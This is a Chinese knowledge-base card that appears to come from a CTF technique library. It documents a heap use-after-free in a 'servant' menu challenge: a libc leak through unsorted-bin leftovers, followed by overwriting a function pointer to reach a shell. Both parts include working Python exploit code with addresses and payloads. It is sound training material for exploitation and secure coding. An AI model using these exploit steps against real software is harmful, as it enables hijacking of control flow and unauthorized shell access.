---
id: ctf-pwn-servant-uaf-funcptr-overwrite-secret-system
title: servant 菜单堆题 UAF/重叠：name 缓冲与含 print_servant_content 函数指针的结构同堆，delete 后再 add 复用已释放块，先借 unsorted fd/bk 泄 main_arena+48 算 libc，再覆写函数指针为程序内置 secret（system("/bin/bash")）或 system + ";sh;" 触发
type: scenario
domain: ctf
path: ctf/pwn
technique: servant-uaf-funcptr-overwrite-secret-system
tags:
- ctf
- pwn
- heap
- uaf
- fastbin
- unsorted-bin
- main-arena
- function-pointer
- i386
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1440
  verified_at: '2026-12-20T21:21:51+08:00'
  notes: 已对照原文 exp 核对：secret_addr=0x08048956、add(256)/delete(1)/delete(0)/add(256,'123')/show(0) 泄 main_arena+48、add(512) 覆盖 print_servant_content 为 secret、第二解 add('128')/add('8',p32(system)+';sh;') 与原文一致；远端地址已去除；卡片无赛事名/题名/flag 值。
url: /docs/ctf/pwn/ctf-pwn-servant-uaf-funcptr-overwrite-secret-system/
draft: false
kb_aliases:
- servant 堆题
- print_servant_content 函数指针覆盖
- secret 后门函数 system("/bin/bash")
- add show delete 菜单 UAF
- unsorted fd bk main_arena+48 泄漏
- fastbin 8 字节块覆盖函数指针 + ;sh;
---

## 一句话结论

菜单堆题（Add/Delete/Print servant，名字按用户输入的 size 分配）存在 UAF/重叠：servant 结构里存有函数指针 `print_servant_content`，而 name 缓冲和结构体在同一堆上；delete 两个 servant 后再 add 会复用已释放块，show 时把未覆盖干净的 unsorted bin 残留 `main_arena+48` 当名字读出来泄露 libc；随后用一次大 name 写入（或 8 字节 fastbin 块）把第 2 个 servant 的 `print_servant_content` 覆写成程序自带的 `secret` 后门（内部直接 `system("/bin/bash")`）或 `system`+`";sh;"`，Print servant 时触发拿 shell。

## 原理

- **调用点**：打印 servant 时程序按 `(*(void (__cdecl **)(void *))servantlist[index])(servantlist[index]);` 把结构体第一个字段当函数指针调用（`print_servant_content(servant)`）；该指针就在堆上结构体内，是明确的覆写目标。
- **UAF / 复用**：`Add` 时按 `size` 分配 name 缓冲；`Delete` 只按索引释放。释放两个名字块后（先删 2 号再删 1 号），1 号块进 unsorted bin，`fd`/`bk` 被写成 `main_arena+48`；之后 `Add` 同样 size 的 servant 会拿回原块，如果写入的 name 很短（如 `'123'`），剩余的 `fd/bk` 残留仍在——`Print` 把 name 当字符串/字节输出时就能读出 `main_arena+48`，减去偏移得到 libc 基址，算出 `system`。
- **覆写函数指针**：再次 `Delete` 后 `Add` 一个更大的 name（如 512），name 数据横跨相邻的 2 号 servant 结构，按偏移填入 `p32(secret)` 覆盖其 `print_servant_content`；`Print` 2 号 servant 即跳到该地址执行。
- **secret 后门**：逆向发现程序里有个 `secret` 函数（本文 0x08048956），内部就是 `system('/bin/bash')`——所以根本不用算 `system` 地址，直接覆盖成 `secret` 即可；若用 `system`，由于 `servant` 指针作参数不可控，需另想办法。
- **第二解法（system + ";sh;"）**：同样先泄 libc 算 `system`，然后 `Delete` 后用 `Add("8", p32(system_addr)+";sh;")`——8 字节 fastbin 块正好落回被释放的块，覆盖原 `fd` 位置的 `print_servant_content` 为 `system`、相邻位置（原 `bk`）为指令 `;sh;`；`Print` 1 号 servant 时即 `system(";sh;")` 成功。

## 触发条件

- 菜单堆题：Add/Delete/Print 结构，name 长度/内容用户可控；
- Delete 后不把指针置空（或 show 仍能访问已释放结构）造成 UAF；
- 结构体内含函数指针（`print_servant_content`）并在 Print 时被调用；
- i386 无 PIE 或已知基址，libc 版本与泄漏偏移匹配。

## 利用步骤

1. 逆向后确认结构：`servantlist[index]` 指向的结构首字段是函数指针，`Print` 会调用它；确认 name 缓冲按 `size` 分配、Delete 仅释放。
2. `Add(256)` 两次（name 一个 `1111` 一个 `/bin/sh`），`Delete(1)`、`Delete(0)` 让块进 unsorted bin（`fd/bk = main_arena+48`）。
3. `Add(256, '123')` 复用回原位置；`Show(0)` 读出残留 `main_arena+48`，减去 libc 偏移算 `system`（也可不算）。
4. `Delete(0)`；`Add(512, padding + ... + p32(secret))` 覆盖 2 号 servant 的 `print_servant_content` 指向 `secret`。
5. `Show(1)` 触发函数指针调用 → `secret()` → `system('/bin/bash')` 拿 shell。
6. 第二解法：`Add(128)`×2 → `Delete(1)`、`Delete(0)` → `Add(128,'CCCC')` → `Show(0)` 读 `CCCC` 后 4 字节得 `arena-48`，`libc = arena-0x1B2780`，`system = libc + symbols['system']`；`Delete(0)` → `Add(8, p32(system)+';sh;')` → `Show(1)`。

## PoC

核心片段（原文 exp，去除了远端地址）：

```python
# 解法一：覆盖为 secret
secret_addr = 0x08048956
add(256, "1111"); add(256, "/bin/sh\x00")
delete(1); delete(0)
add(256, '123')
main_arena_addr = show(0)                       # 读出 main_arena+48
delete(0)
add(512, '\x00'*(16*0x10+8-22) + '/bin/sh\x00' + '\x00'*(22-8) + p32(secret_addr))
# 之后 show(1) 触发 print_servant_content -> secret -> system('/bin/bash')
```

```python
# 解法二：system + ';sh;'
add('128','AAAAAAAA'); add('128','BBBBBBBB')
delete('1'); delete('0')
add('128','CCCC')
show('0'); p.recvuntil('CCCC')
arena_addr = u32(p.recv(4)) - 48
libc_addr = arena_addr - 0x1B2780               # 本地 libc 偏移
system_addr = libc_addr + libc.symbols['system']
delete('0')
add('8', p32(system_addr) + ';sh;')
show('1')
```

激活调用点：`(*(void (__cdecl **)(void *))servantlist[index])(servantlist[index]);`

## 变体与关联

- 关联：[[ctf-pwn-uaf-fastbin-reuse-record-funcptr-system-dollar0]]（record 结构函数指针 UAF + fastbin 复用覆写成 system 的同类思路）。
- 关联：[[ctf-pwn-free-index-unchecked-fake-chunk-fastbin-bss-freehook-system]]（fastbin 投毒改表项）。
- 变体：无 `secret` 后门时用 `system` + 可控参数（把参数放结构体相邻字段）；或用 one_gadget 覆盖函数指针。
- 变体：libc 泄漏也可走未排序 bin 的 `fd/bk` 残留、或先泄露 GOT 再算。

## 检测与防御

- 本卡为 CTF 堆题解题手法。
- 程序侧修复：Delete 后清空指针；结构体函数指针放只读区或用虚表+校验；`show` 不输出已释放内存。
- 做题侧要点：先看结构体是否含调用点（函数指针），再看能否用 free 残留的 libc 指针泄基址；有后门函数直接覆盖后门省去 libc 计算。
